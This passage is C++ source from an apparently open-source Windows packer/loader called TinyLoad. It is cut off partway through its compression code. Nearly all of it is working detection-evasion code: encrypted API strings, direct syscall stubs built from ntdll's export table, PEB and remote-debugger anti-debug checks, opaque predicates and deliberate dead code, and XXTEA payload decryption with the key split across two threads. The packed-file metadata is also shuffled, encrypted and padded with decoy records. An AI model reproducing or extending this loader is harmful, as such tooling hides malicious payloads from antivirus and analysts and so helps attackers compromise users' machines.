// Tinyload v7.5, MIT license, https://github.com/iamsopotatoe-coder/TinyLoad/
#include <windows.h>
#include <vector>
#include <string>
#include <fstream>
#include <cstdio>

// ansi colors
#define CLR_RED "\033[31m"
#define CLR_GRN "\033[32m"
#define CLR_YEL "\033[33m"
#define CLR_CYN "\033[36m"
#define CLR_RST "\033[0m"
#include <cstring>
#include <cstdint>
#include <algorithm>
#include <random>
#include <numeric>

using Bytes = std::vector<BYTE>;

// stub wrappers
static FARPROC g_Real_GetModuleHandleA;
static FARPROC g_Real_GetProcAddress;
static FARPROC g_Real_ExitProcess;
static FARPROC g_Real_VirtualAlloc;

static HMODULE WINAPI Stub_GetModuleHandleA(LPCSTR n) {
    return ((decltype(&GetModuleHandleA))g_Real_GetModuleHandleA)(n);
}
static FARPROC WINAPI Stub_GetProcAddress(HMODULE m, LPCSTR n) {
    return ((decltype(&GetProcAddress))g_Real_GetProcAddress)(m, n);
}
static void WINAPI Stub_ExitProcess(UINT c) {
    ((decltype(&ExitProcess))g_Real_ExitProcess)(c);
}
static LPVOID WINAPI Stub_VirtualAlloc(LPVOID a, SIZE_T s, DWORD t, DWORD p) {
    return ((decltype(&VirtualAlloc))g_Real_VirtualAlloc)(a, s, t, p);
}

// You will see encrypted strings trougout this code, they are XOR'ed to avoid them being plaintext. decrypted by sdec2() using a positional XOR cipher (buf[i] = enc[i] ^ (key + i)).
// Keys are stored per string in StubHook 
struct StubHook { const BYTE* dll; uint8_t dllLen; const BYTE* name; uint8_t nameLen; uint8_t key; FARPROC* realStore; FARPROC wrapper; };
static const BYTE _ed_k32[] = {0x3A,0x37,0x21,0x3A,0x30,0x3A,0x64,0x6A,0x77,0x3E,0x37,0x30};
static const BYTE _ed_gmha[] = {0x70,0x5D,0x4D,0x77,0x54,0x58,0x48,0x52,0x5A,0x08,0x20,0x2C,0x27,0x28,0x20,0x07};
static const BYTE _ed_gpa[] = {0x06,0x27,0x37,0x14,0x37,0x29,0x24,0x09,0x2D,0x2E,0x39,0x29,0x3E,0x3D};
static const BYTE _ed_ep[] = {0x66,0x5C,0x4C,0x52,0x77,0x5A,0x46,0x49,0x4E,0x5F,0x5E};
static const BYTE _ed_va[] = {0x4F,0x73,0x69,0x68,0x68,0x7F,0x73,0x61,0x4D,0x4E,0x4C,0x47};
static const BYTE _ed_sig[] = {0x02,0x1E,0x16,0x00,0x16,0x1F,0x6B,0x6D};
static StubHook g_hooks[] = {
    {_ed_k32,12, _ed_gmha,16, 0x37, &g_Real_GetModuleHandleA, (FARPROC)Stub_GetModuleHandleA},
    {_ed_k32,12, _ed_gpa, 14, 0x41, &g_Real_GetProcAddress,    (FARPROC)Stub_GetProcAddress},
    {_ed_k32,12, _ed_ep,   11, 0x23, &g_Real_ExitProcess,       (FARPROC)Stub_ExitProcess},
    {_ed_k32,12, _ed_va,   12, 0x19, &g_Real_VirtualAlloc,      (FARPROC)Stub_VirtualAlloc},
};
static int g_hookCount = sizeof(g_hooks) / sizeof(g_hooks[0]);

// pre-decrypted
static char _pd_sig[9];
static char _pd_k32[13];

// noise table
struct NoiseEnt { const BYTE* enc; size_t n; uint8_t k; };
static NoiseEnt g_noise[] = {
    {_ed_sig, 8, 0x56},
    {_ed_k32, 12, 0x37},
    {_ed_gmha, 16, 0x37},
    {_ed_gpa, 14, 0x41},
    {_ed_ep, 11, 0x23},
    {_ed_va, 12, 0x19},
};

// xor decrypt
static char* sdec2(char* buf, const BYTE* enc, size_t n, uint8_t k) {
    for (size_t i = 0; i < n; i++) {
        buf[i] = enc[i] ^ (uint8_t)(k + i);
    }
    buf[n] = 0; return buf;
}

static void initStrings() {
    sdec2(_pd_sig, _ed_sig, 8, 0x56);
    sdec2(_pd_k32, _ed_k32, 12, 0x37);
}

__attribute__((noinline)) __attribute__((used)) static void noiseDecrypt() {
    volatile char junk[64];
    int n = sizeof(g_noise)/sizeof(g_noise[0]);
    int idx = (int)(((uintptr_t)&junk * 2654435761u) >> 5) % n;
    sdec2((char*)junk, g_noise[idx].enc, g_noise[idx].n, g_noise[idx].k);
}

// opaque predicates
static volatile uint64_t g_opqA = 0x6A09E6673C6EF372ull;

// x^3 + x = x(x^2+1) is even for every integer x
__attribute__((noinline)) static bool opqTrue() {
    volatile uint64_t x = g_opqA;
    return ((x * x * x + x) & 1) == 0;
}
// x^2 always shares parity with x
__attribute__((noinline)) static bool opqFalse() {
    volatile uint64_t x = g_opqA ^ 0xFF00FF00FF00FF00ull;
    return ((x * x) & 1) != (x & 1);
}
// plausible dead work
__attribute__((noinline)) static void opqDead(void* p, size_t n) {
    uint64_t h = 0x9E3779B97F4A7C15ull;
    for (size_t i = 0; i + 8 <= n; i += 8) {
        h = (h ^ (((uint64_t*)p)[i / 8] + i)) * 0x9E3779B97F4A7C15ull;
    }
    g_opqA = h; // side effect only touches the opaque seed
}

// direct syscalls
#ifndef THREAD_ALL_ACCESS
#define THREAD_ALL_ACCESS 0x1FFFFF
#endif

static BYTE* g_ss = nullptr;
#define SS_SZ 12
enum { SS_AllocVM, SS_ProtectVM, SS_WaitObj, SS_CreateTh, SS_Delay, SS_Close, SS_QueryInfo, SS_SetInfo, SS_COUNT };

static DWORD ssnGet(const char* name) {
    HANDLE f = CreateFileA("C:\\Windows\\System32\\ntdll.dll", GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, 0, NULL);
    if (f == INVALID_HANDLE_VALUE) return 0;
    DWORD sz = GetFileSize(f, NULL);
    HANDLE m = CreateFileMappingA(f, NULL, PAGE_READONLY, 0, 0, NULL);
    CloseHandle(f);
    if (!m) return 0;
    BYTE* buf = (BYTE*)MapViewOfFile(m, FILE_MAP_READ, 0, 0, 0);
    CloseHandle(m);
    if (!buf) return 0;
    IMAGE_NT_HEADERS64* nt = (IMAGE_NT_HEADERS64*)(buf + ((IMAGE_DOS_HEADER*)buf)->e_lfanew);
    auto* ed = &nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];
    IMAGE_EXPORT_DIRECTORY* exp = (IMAGE_EXPORT_DIRECTORY*)(buf + ed->VirtualAddress);
    DWORD* names = (DWORD*)(buf + exp->AddressOfNames);
    WORD*  ords  = (WORD*)(buf + exp->AddressOfNameOrdinals);
    DWORD* funcs = (DWORD*)(buf + exp->AddressOfFunctions);
    DWORD r = 0;
    for (DWORD i = 0; i < exp->NumberOfNames; i++) {
        if (!strcmp((char*)(buf + names[i]), name)) {
            DWORD rva = funcs[ords[i]];
            if (rva >= ed->VirtualAddress && rva < ed->VirtualAddress + ed->Size) break;
            r = *(DWORD*)(buf + rva + 4);
            break;
        }
    }
    UnmapViewOfFile(buf);
    return r;
}

__attribute__((noinline)) static void sysInit() {
    g_ss = (BYTE*)VirtualAlloc(NULL, SS_COUNT * SS_SZ, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!g_ss) return;
    const char* tbl[SS_COUNT] = {"NtAllocateVirtualMemory","NtProtectVirtualMemory","NtWaitForSingleObject",
        "NtCreateThreadEx","NtDelayExecution","NtClose","NtQueryInformationProcess","NtSetInformationThread"};
    for (int i = 0; i < SS_COUNT; i++) {
        BYTE* s = g_ss + i * SS_SZ;
        s[0]=0x4C; s[1]=0x8B; s[2]=0xD1; s[3]=0xB8;
        *(DWORD*)(s+4) = ssnGet(tbl[i]);
        s[8]=0x0F; s[9]=0x05; s[10]=0xC3; s[11]=0x90;
    }
    DWORD old;
    VirtualProtect(g_ss, SS_COUNT * SS_SZ, PAGE_EXECUTE_READ, &old);
}

// typed wrappers
typedef NTSTATUS(NTAPI* pNtAlloc)(HANDLE,PVOID*,ULONG_PTR,PSIZE_T,ULONG,ULONG);
typedef NTSTATUS(NTAPI* pNtProt)(HANDLE,PVOID*,PSIZE_T,ULONG,PULONG);
typedef NTSTATUS(NTAPI* pNtWait)(HANDLE,BOOLEAN,PLARGE_INTEGER);
typedef NTSTATUS(NTAPI* pNtCreate)(PHANDLE,ACCESS_MASK,PVOID,HANDLE,PVOID,PVOID,ULONG,ULONG_PTR,SIZE_T,SIZE_T,PVOID);
typedef NTSTATUS(NTAPI* pNtDelay)(BOOLEAN,PLARGE_INTEGER);
typedef NTSTATUS(NTAPI* pNtClose)(HANDLE);
typedef NTSTATUS(NTAPI* pNtQuery)(HANDLE,DWORD,PVOID,ULONG,PULONG);
typedef NTSTATUS(NTAPI* pNtSetInfo)(HANDLE,DWORD,PVOID,ULONG);

static pNtAlloc  _NtAllocVM;
static pNtProt   _NtProtectVM;
static pNtWait   _NtWaitObj;
static pNtCreate _NtCreateTh;
static pNtDelay  _NtDelayExec;
static pNtClose  _NtClose;
static pNtQuery  _NtQueryInfo;
static pNtSetInfo _NtSetInfoTh;

static void sysBind() {
    _NtAllocVM   = (pNtAlloc)&g_ss[SS_AllocVM*SS_SZ];
    _NtProtectVM = (pNtProt)&g_ss[SS_ProtectVM*SS_SZ];
    _NtWaitObj   = (pNtWait)&g_ss[SS_WaitObj*SS_SZ];
    _NtCreateTh  = (pNtCreate)&g_ss[SS_CreateTh*SS_SZ];
    _NtDelayExec = (pNtDelay)&g_ss[SS_Delay*SS_SZ];
    _NtClose     = (pNtClose)&g_ss[SS_Close*SS_SZ];
    _NtQueryInfo = (pNtQuery)&g_ss[SS_QueryInfo*SS_SZ];
    _NtSetInfoTh = (pNtSetInfo)&g_ss[SS_SetInfo*SS_SZ];
}

#define NtAllocVM  (*_NtAllocVM)
#define NtProtVM   (*_NtProtectVM)
#define NtWaitObj  (*_NtWaitObj)
#define NtCreateTh (*_NtCreateTh)
#define NtDelay    (*_NtDelayExec)
#define NtClose    (*_NtClose)
#define NtQuery    (*_NtQueryInfo)
#define NtSetInfo  (*_NtSetInfoTh)

//dual thread key recombination
// v7.5: the encoded key words live in the Tail (pxEnc[]) and are unmasked with
// stubKey-derived masks -- the old .pxkey section block with fixed XOR constants
// is gone.
struct PxTR_Context {
    DWORD k[4];          // [0,1] from Thread A, [2,3] from Thread B
    HANDLE fenceEvent;
    BYTE* target;
    SIZE_T length;
    DWORD* enc;          // encoded key words from Tail.pxEnc (copied; scrubbed after use)
    const DWORD* mask;   // pxKeyMask(stubKey, j)
};

#define XXTEA_DELTA 0x9E3779B9

#define XXTEA_MX (((z>>5^y<<2)+(y>>3^z<<4))^((sum^y)+(ctx->k[(p&3)^e]^z)))
static void xxteaDecrypt(PxTR_Context* ctx, DWORD* v, int n) {
    DWORD y = v[0], z, sum = (DWORD)((6 + 52/n) * (uint64_t)XXTEA_DELTA);
    unsigned p, rounds = 6 + 52/n, e;
    do {
        e = (sum >> 2) & 3;
        for (p = n - 1; p > 0; p--) {
            z = v[p - 1];
            y = v[p] -= XXTEA_MX;
        }
        z = v[n - 1];
        y = v[0] -= XXTEA_MX;
        sum -= XXTEA_DELTA;
    } while (--rounds);
}
#undef XXTEA_MX

// Encrypt key is passed as explicit array
#define XXTEA_MX (((z>>5^y<<2)+(y>>3^z<<4))^((sum^y)+(key[(p&3)^e]^z)))
static void xxteaEncrypt(DWORD* v, int n, const DWORD key[4]) {
    DWORD y, z, sum = 0;
    unsigned p, rounds = 6 + 52/n, e;
    z = v[n - 1];
    do {
        sum += XXTEA_DELTA;
        e = (sum >> 2) & 3;
        for (p = 0; p < n - 1; p++) {
            y = v[p + 1];
            z = v[p] += XXTEA_MX;
        }
        y = v[0];
        z = v[n - 1] += XXTEA_MX;
    } while (--rounds);
}
#undef XXTEA_MX
#undef XXTEA_DELTA

// Encoded key words now live in the Tail (pxEnc[]); see pxKeyMask().


static DWORD WINAPI PxTR_ThreadA(LPVOID p) {
    PxTR_Context* ctx = (PxTR_Context*)p;
    // decode Thread A's key halves
    DWORD k0 = ctx->enc[0] ^ ctx->mask[0];
    DWORD k1 = ctx->enc[1] ^ ctx->mask[1];
    NtWaitObj(ctx->fenceEvent, FALSE, NULL);
    // recombine transiently
    ctx->k[0] = k0; ctx->k[1] = k1;
    // fall back to XOR for short/remainder
    SIZE_T nWords = ctx->length / 4;
    if (nWords >= 2) {
        xxteaDecrypt(ctx, (DWORD*)ctx->target, (int)nWords);
    }
    DWORD tailKey = k0 ^ k1 ^ ctx->k[2] ^ ctx->k[3];
    for (size_t i = nWords * 4; i < ctx->length; i++)
        ctx->target[i] ^= (BYTE)(tailKey >> ((i & 3) * 8));
    // obfuscae all key material
    ctx->k[0] = 0; ctx->k[1] = 0; ctx->k[2] = 0; ctx->k[3] = 0;
    ctx->enc[0] = 0; ctx->enc[1] = 0;
    return 0;
}

static DWORD WINAPI PxTR_ThreadB(LPVOID p) {
    PxTR_Context* ctx = (PxTR_Context*)p;
    ctx->k[2] = ctx->enc[2] ^ ctx->mask[2];
    ctx->k[3] = ctx->enc[3] ^ ctx->mask[3];
    ctx->enc[2] = 0; ctx->enc[3] = 0;
    SetEvent(ctx->fenceEvent);
    return 0;
}

__attribute__((noinline)) bool isDebugged() {
    // PEB checks (x64)
    BYTE* peb = (BYTE*)__readgsqword(0x60);
    if (peb) {
        if (*(peb + 2)) return true;           // BeingDebugged
        if (*(DWORD*)(peb + 0xBC) & 0x70) return true; // NtGlobalFlag
    }
    if (IsDebuggerPresent()) return true;
    BOOL remote = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &remote);
    if (remote) return true;
    return false;
}

enum {
    HLT_I, NOP_I, LDI_I, MOV_I, ADD_I, SUB_I, MUL_I,
    XOR_I, AND_I, OR_I, SHL_I, SHR_I, ROL_I, ROR_I, NOT_I,
    ADDI_I, XORI_I, ANDI_I, MULI_I, ROLI_I, RORI_I,
    LDB_I, STB_I, CMP_I, JMP_I, JNZ_I, CALL_I, RET_I,
    NUM_OPS
};

// SHAX256
struct SHAX256 { uint32_t s[8]; uint64_t n; uint8_t b[64]; };
static const uint32_t _K[64] = {
    0x428a2f98,0x71374491,0xb5c0fbcf,0xe9b5dba5,0x3956c25b,0x59f111f1,0x923f82a4,0xab1c5ed5,
    0xd807aa98,0x12835b01,0x243185be,0x550c7dc3,0x72be5d74,0x80deb1fe,0x9bdc06a7,0xc19bf174,
    0xe49b69c1,0xefbe4786,0x0fc19dc6,0x240ca1cc,0x2de92c6f,0x4a7484aa,0x5cb0a90c,0x76f988da,
    0x983e5152,0xa831c66d,0xb00327c8,0xbf597fc7,0xc6e00bf3,0xd5a79147,0x06ca6351,0x14292967,
    0x27b70a85,0x2e1b2138,0x4d2c6dfc,0x53380d13,0x650a7354,0x766a0abb,0x81c2c92e,0x92722c85,
    0xa2bfe8a1,0xa81a664b,0xc24b8b70,0xc76c51a3,0xd192e819,0xd6990624,0xf40e3585,0x106aa070,
    0x19a4c116,0x1e376c08,0x2748774c,0x34b0bcb5,0x391c0cb3,0x4ed8aa4a,0x5b9cca4f,0x682e6ff3,
    0x748f82ee,0x78a5636f,0x84c87814,0x8cc70208,0x90befffa,0xa4506ceb,0xbef9a3f7,0xc67178f2
};
static void _shax(SHAX256* ctx, const uint8_t* data) {
    uint32_t a,b,c,d,e,f,g,h,i,j,t1,t2,m[64];
    for(i=0,j=0;i<16;i++,j+=4)
        m[i]=((uint32_t)data[j]<<24)|((uint32_t)data[j+1]<<16)|((uint32_t)data[j+2]<<8)|data[j+3];
    for(;i<64;i++) m[i]=(m[i-2]>>17|m[i-2]<<15)^(m[i-2]>>19|m[i-2]<<13)^(m[i-2]>>10)+m[i-7]+(m[i-15]>>7|m[i-15]<<25)^(m[i-15]>>18|m[i-15]<<14)^(m[i-15]>>3)+m[i-16];
    a=ctx->s[0];b=ctx->s[1];c=ctx->s[2];d=ctx->s[3];
    e=ctx->s[4];f=ctx->s[5];g=ctx->s[6];h=ctx->s[7];
    for(i=0;i<64;i++){
        t1=h+(e>>6|e<<26)^(e>>11|e<<21)^(e>>25|e<<7)+((e&f)^(~e&g))+_K[i]+m[i];
        t2=(a>>2|a<<30)^(a>>13|a<<19)^(a>>22|a<<10)+((a&b)^(a&c)^(b&c));
        h=g;g=f;f=e;e=d+t1;d=c;c=b;b=a;a=t1+t2;
    }
    ctx->s[0]+=a;ctx->s[1]+=b;ctx->s[2]+=c;ctx->s[3]+=d;
    ctx->s[4]+=e;ctx->s[5]+=f;ctx->s[6]+=g;ctx->s[7]+=h;
}
static void shax256i(SHAX256* ctx) {ctx->s[0]=0x6a09e667;ctx->s[1]=0xbb67ae85;ctx->s[2]=0x3c6ef372;ctx->s[3]=0xa54ff53a;ctx->s[4]=0x510e527f;ctx->s[5]=0x9b05688c;ctx->s[6]=0x1f83d9ab;ctx->s[7]=0x5be0cd19;ctx->n=0;}
static void shax256u(SHAX256* ctx, const uint8_t* d, size_t len) {
    for(size_t i=0;i<len;i++){ctx->b[ctx->n&63]=d[i];if((++ctx->n&63)==0)_shax(ctx,ctx->b);}
}
static void shax256f(SHAX256* ctx, uint8_t* out) {
    uint64_t bits=ctx->n*8; uint8_t p=0x80; shax256u(ctx,&p,1);
    while((ctx->n&63)!=56){uint8_t z=0;shax256u(ctx,&z,1);}
    for(int i=7;i>=0;i--){uint8_t b=(uint8_t)(bits>>(i*8));shax256u(ctx,&b,1);}
    for(int i=0;i<8;i++){out[i*4]=(uint8_t)(ctx->s[i]>>24);out[i*4+1]=(uint8_t)(ctx->s[i]>>16);out[i*4+2]=(uint8_t)(ctx->s[i]>>8);out[i*4+3]=(uint8_t)ctx->s[i];}
}

#pragma pack(push, 1)
struct Tail {
    char sig[8];
    DWORD origSz;
    DWORD packSz;
    BYTE flags;
    uint64_t dispOff[NUM_OPS];
    BYTE subtables[4][8];
    DWORD vmCodeSz;
    uint64_t dispKey;
    // canary
    uint32_t canaryOff[8];
    BYTE     canaryExp[8];
    BYTE     canaryCnt;
    // payload integrity
    uint8_t  payHash[8];
    // chunk splitting
    uint32_t chunkOff[4];
    uint32_t chunkSz[4];
    uint8_t  chunkOrder[4];
    uint8_t  chunkCnt;
    // v7.5: encoded XXTEA key words; real key = pxEnc[j] ^ pxKeyMask(stubKey, j)
    DWORD    pxEnc[4];
};
#pragma pack(pop)

#define TAIL_SERIALIZED_SZ (sizeof(Tail) + TF_COUNT * 3)

// v7.5 (#3): up to 8 decoy TLV records (3-byte header + up to 16 payload bytes)
#define TAIL_MAX_DECOYS 8
#define TAIL_DECOY_MAX (3 + 16)
#define TAIL_SER_MAX (TAIL_SERIALIZED_SZ + TAIL_MAX_DECOYS * TAIL_DECOY_MAX)

// v7.5 (#4): VM-protected nonce region, placed between the stub image and the
// Tail at a position the stub can locate without any decryption (the tail
// offset field is XOR'd with baseKey). All fields are obfuscated with baseKey
// only, so the stub recovers the nonce -- and thus stubKey -- before it can
// decrypt anything else. vmCode is padded to a fixed size with encoded NOPs so
// the region has a deterministic layout.
#define NVM_CODE_SZ 1024
#pragma pack(push, 1)
struct NvmHead {
    BYTE     vmCode[NVM_CODE_SZ];      // decryptor bytecode (XOR baseKey stream)
    BYTE     subtables[4][8];          // opcode tables (XOR baseKey stream)
    uint64_t dispOff[NUM_OPS];         // label offsets (already dispKey-XORed)
    uint64_t dispKeyX;                 // dispKey ^ baseKey
    BYTE     encNonce[16];             // VM-encrypted nonce
};
#pragma pack(pop)
#define NVM_REGION_SZ sizeof(NvmHead)


// Tail field table for shuffled serialization
enum { TF_SIG, TF_ORIGSZ, TF_PACKSZ, TF_FLAGS, TF_DISPOFF, TF_SUBTABLES,
       TF_VMCODESZ, TF_DISPKEY, TF_CANARYOFF, TF_CANARYEXP, TF_CANARYCNT,
       TF_PAYHASH, TF_CHUNKOFF, TF_CHUNKSZ, TF_CHUNKORDER, TF_CHUNKCNT,
       TF_PXKEY, TF_COUNT };
struct TailField { uint8_t id; uint16_t off; uint16_t sz; };
static const TailField g_tailFields[TF_COUNT] = {
    {TF_SIG,        offsetof(Tail,sig),        sizeof(((Tail*)0)->sig)},
    {TF_ORIGSZ,     offsetof(Tail,origSz),     sizeof(((Tail*)0)->origSz)},
    {TF_PACKSZ,     offsetof(Tail,packSz),     sizeof(((Tail*)0)->packSz)},
    {TF_FLAGS,      offsetof(Tail,flags),      sizeof(((Tail*)0)->flags)},
    {TF_DISPOFF,    offsetof(Tail,dispOff),    sizeof(((Tail*)0)->dispOff)},
    {TF_SUBTABLES,  offsetof(Tail,subtables),  sizeof(((Tail*)0)->subtables)},
    {TF_VMCODESZ,   offsetof(Tail,vmCodeSz),   sizeof(((Tail*)0)->vmCodeSz)},
    {TF_DISPKEY,    offsetof(Tail,dispKey),    sizeof(((Tail*)0)->dispKey)},
    {TF_CANARYOFF,  offsetof(Tail,canaryOff),  sizeof(((Tail*)0)->canaryOff)},
    {TF_CANARYEXP,  offsetof(Tail,canaryExp),  sizeof(((Tail*)0)->canaryExp)},
    {TF_CANARYCNT,  offsetof(Tail,canaryCnt),  sizeof(((Tail*)0)->canaryCnt)},
    {TF_PAYHASH,    offsetof(Tail,payHash),    sizeof(((Tail*)0)->payHash)},
    {TF_CHUNKOFF,   offsetof(Tail,chunkOff),   sizeof(((Tail*)0)->chunkOff)},
    {TF_CHUNKSZ,    offsetof(Tail,chunkSz),    sizeof(((Tail*)0)->chunkSz)},
    {TF_CHUNKORDER, offsetof(Tail,chunkOrder), sizeof(((Tail*)0)->chunkOrder)},
    {TF_CHUNKCNT,   offsetof(Tail,chunkCnt),   sizeof(((Tail*)0)->chunkCnt)},
    {TF_PXKEY,      offsetof(Tail,pxEnc),      sizeof(((Tail*)0)->pxEnc)},
};

static void tlvCrypt(BYTE* p, size_t n, uint32_t seed); // defined next to stubHash

static Bytes serializeTail(const Tail& t, uint32_t seed) {
    Bytes out;
    out.reserve(TAIL_SER_MAX);
    int order[TF_COUNT];
    for (int i = 0; i < TF_COUNT; i++) order[i] = i;
    // Fisher Yates
    uint32_t s = seed;
    for (int i = TF_COUNT - 1; i > 0; i--) {
        s = s * 1103515245 + 12345;
        int j = (int)(((uint64_t)s * (i + 1)) >> 32);
        int tmp = order[i]; order[i] = order[j]; order[j] = tmp;
    }
    // v7.5 (#3): build records (real + decoys), then shuffle the whole set, so
    // both record order and the stream length vary per pack.
    std::vector<Bytes> recs;
    recs.reserve(TF_COUNT + TAIL_MAX_DECOYS);
    for (int fi = 0; fi < TF_COUNT; fi++) {
        const auto& f = g_tailFields[order[fi]];
        Bytes r;
        r.push_back(f.id); r.push_back(f.sz & 0xFF); r.push_back((f.sz >> 8) & 0xFF);
        r.insert(r.end(), (BYTE*)&t + f.off, (BYTE*)&t + f.off + f.sz);
        recs.push_back(std::move(r));
    }
    // decoy records: ids beyond TF_COUNT, random sizes
    for (int d = 0; d < TAIL_MAX_DECOYS; d++) {
        s = s * 1103515245 + 12345;
        int present = (int)((s >> 24) & 1);          // ~half the packs carry each decoy
        s = s * 1103515245 + 12345;
        if (!present) continue;
        Bytes r;
        r.push_back((BYTE)(TF_COUNT + ((s >> 16) & 0x3F)));  // 17..80
        s = s * 1103515245 + 12345;
        uint16_t dsz = (uint16_t)((s >> 20) & 0x0F);         // 0..15
        r.push_back(dsz & 0xFF); r.push_back((dsz >> 8) & 0xFF);
        for (uint16_t b = 0; b < dsz; b++) {
            s = s * 1103515245 + 12345;
            r.push_back((BYTE)(s >> 16));
        }
        recs.push_back(std::move(r));
    }
    // shuffle records
    for (int i = (int)recs.size() - 1; i > 0; i--) {
        s = s * 1103515245 + 12345;
        int j = (int)(((uint64_t)s * (i + 1)) >> 32);
        std::swap(recs[i], recs[j]);
    }
    for (const auto& r : recs) {
        out.insert(out.end(), r.begin(), r.end());
    }
    // v7.5 (#2): keystream over the whole TLV stream
    tlvCrypt(out.data(), out.size(), seed);
    return out;
}

static bool parseTail(const Bytes& data, size_t pos, Tail& t, size_t endPos) {    memset(&t, 0, sizeof(t));
    int fieldsFound = 0;
    while (pos + 3 <= endPos && fieldsFound < TF_COUNT) {
        uint8_t id = data[pos];
        uint16_t sz = data[pos + 1] | ((uint16_t)data[pos + 2] << 8);
        pos += 3;
        if (pos + sz > endPos) return false;
        // v7.5 (#3): tolerate decoy records -- unknown ids and known ids with a
        // wrong size are skipped, not fatal
        if (id >= TF_COUNT) { pos += sz; continue; }
        const auto& f = g_tailFields[id];
        if (sz != f.sz) { pos += sz; continue; }
        memcpy((BYTE*)&t + f.off, &data[pos], sz);
        pos += sz;
        fieldsFound++;
    }
    return fieldsFound == TF_COUNT;
}

// per subtable keys
static void xorOpmap(BYTE* sub, const Tail& t, const BYTE* vmCode, const BYTE* pay) {
    uint32_t baseH = 0x811C9DC5u;
    auto feedBase = [&](uint8_t b) { baseH ^= b; baseH *= 0x01000193u; };
    for (int i = 0; i < 4; i++) {
        feedBase((uint8_t)(t.origSz >> (i * 8)));
        feedBase((uint8_t)(t.packSz >> (i * 8)));
        feedBase((uint8_t)(t.vmCodeSz >> (i * 8)));
    }
    for (int tbl = 0; tbl < 4; tbl++) {
        uint32_t h = baseH;
        auto feed = [&](uint8_t b) { h ^= b; h *= 0x01000193u; };
        feed((uint8_t)tbl);
        DWORD vmLim = t.vmCodeSz < 32 ? t.vmCodeSz : 32;
        DWORD payLim = t.packSz < 32 ? t.packSz : 32;
        DWORD vmOff = vmLim ? (tbl * 8) % vmLim : 0;
        DWORD payOff = payLim ? (tbl * 8) % payLim : 0;
        // Lets clean this up with braces, ok slavik?
        if (vmCode) {
            for (DWORD i = 0; i < 8 && (vmOff + i) < vmLim; i++) {
                feed(vmCode[vmOff + i]);
            }
        } else {
            for (int i = 0; i < 8; i++) {
                feed((uint8_t)(tbl ^ i));
            }
        }
        if (pay) {
            for (DWORD i = 0; i < 8 && (payOff + i) < payLim; i++) {
                feed(pay[payOff + i]);
            }
        } else for (int i = 0; i < 8; i++) {
            feed((uint8_t)(~tbl ^ i));
        }
        for (int i = 0; i < 8; i++) {
            feed((uint8_t)i);
            sub[tbl * 8 + i] ^= (uint8_t)((h >> 24) ^ (h >> 16) ^ (h >> 8) ^ h);
        }
    }
}

// dead code
__attribute__((used)) static DWORD dead_crc32(const BYTE* d, size_t n) {
    DWORD c = 0xFFFFFFFF;
    for (size_t i = 0; i < n; i++) {
        c ^= d[i];
        for (int j = 0; j < 8; j++) c = (c >> 1) ^ (0xEDB88320 & -(c & 1));
    }
    return ~c;
}
__attribute__((used)) static bool dead_checkBP() {
    // alt debug check
    BYTE* peb = (BYTE*)__readgsqword(0x60);
    return peb && *(peb + 2);
}
__attribute__((used)) static void dead_scramble(char* b, size_t n, DWORD s) {
    for (size_t i = 0; i < n; i++) {
        s = s * 1103515245 + 12345;
        b[i] ^= (char)(s >> 16);
    }
}
__attribute__((used)) static int dead_strlen_safe(const char* s, int max) {
    int i = 0;
    while (s && i < max && s[i]) {
        i++;
    }
    return i;
}
__attribute__((used)) static bool dead_isPe(const BYTE* d, size_t n) {
    if (n < 64) {
        return false;
    }
    if (d[0] != 'M' || d[1] != 'Z') {
        return false;
    }
    DWORD pe = *(DWORD*)(d + 0x3C);
    return pe < n && *(DWORD*)(d + pe) == 0x00004550;
}

Bytes loadFile(const std::string& p) {
    std::ifstream f(p, std::ios::binary | std::ios::ate);
    if (!f) {
        return {};
    }
    Bytes b((size_t)f.tellg());
    f.seekg(0);
    f.read((char*)b.data(), b.size());
    return b;
}

bool saveFile(const std::string& p, const Bytes& d) {
    std::ofstream f(p, std::ios::binary);
    f.write((char*)d.data(), d.size());
    return f.good();
}

// fold over the stub .text only ("baseKey"). v7.5: the real working key
// ("stubKey") = mixNonce(baseKey, nonce) where the nonce is recovered from the
// VM-protected region at the end of the stub image -- see NvmHead.
static uint64_t stubHash(const Bytes& b) {
    uint64_t k = 0x9E3779B97F4A7C15ull;
    for (size_t i = 0x1000; i < b.size() && i < 0x2000; i++) {
        k = (k ^ b[i]) * 0x9E3779B97F4A7C15ull;
    }
    return k;
}

// v7.5: working key = baseKey mixed with the per-pack nonce (recovered via VM)
static uint64_t mixNonce(uint64_t baseKey, const BYTE nonce[16]) {
    uint64_t a, b;
    memcpy(&a, nonce, 8);
    memcpy(&b, nonce + 8, 8);
    uint64_t v = a * 0x9E3779B97F4A7C15ull;
    v ^= (b << 17) | (b >> 47);
    return baseKey ^ v;
}

// v7.5: keystream over the serialized TLV stream (#2) -- seeded from
// stubKey ^ final file size, so the whole tail is opaque without the keys.
static void tlvCrypt(BYTE* p, size_t n, uint32_t seed) {
    uint32_t s = seed;
    for (size_t i = 0; i < n; i++) {
        s = s * 1664525u + 1013904223u;
        p[i] ^= (BYTE)(s >> 24);
    }
}


// v7.5: per-word mask for the XXTEA key material stored in the Tail (pxEnc[]).
// Derived from stubKey -- no fixed magic constants, and no guard scan needed.
static DWORD pxKeyMask(uint64_t stubKey, int j) {
    uint64_t v = stubKey ^ (0x9E3779B97F4A7C15ull * (uint64_t)(j + 1));
    v = (v << 31) | (v >> 33);
    return (DWORD)(v ^ (v >> 32));
}


// lz v2
#define LZ_WINDOW 0xFFFFF
#define LZ_MAXMATCH 258
#define LZ_MINMATCH 3
#define LZ_HSIZE (1 << 16)
#define LZ_DSYM 21   // dist buckets for 1M window
#define LZ_REP 21    // repeat dist symbols rep0..3
#define LZ_DTAB (LZ_REP + 4)
#define LZ_HSZ 269   // (512+1)/2 + (LZ_DTAB+1)/2

struct BitW {
    Bytes* b; uint32_t acc; int nb;
    BitW(Bytes* b) : b(b), acc(0), nb(0) {}
    void put(uint32_t v, int n) {
        for (int i = 0; i < n; i++) {
            acc |= ((v >> i) & 1u) << nb;
            if (++nb == 8) { b->push_back((BYTE)acc); acc = 0; nb = 0; }
        }
    }
    // msb first, for huff codes
    void putM(uint32_t v, int n) {
        for (int i = n - 1; i >= 0; i--) put((v >> i) & 1u, 1);
    }
    void flush() { if (nb) { b->push_back((BYTE)acc); acc = 0; nb = 0; } }
};
struct BitR {
    const BYTE* p; size_t n, pos; uint32_t acc; int nb;
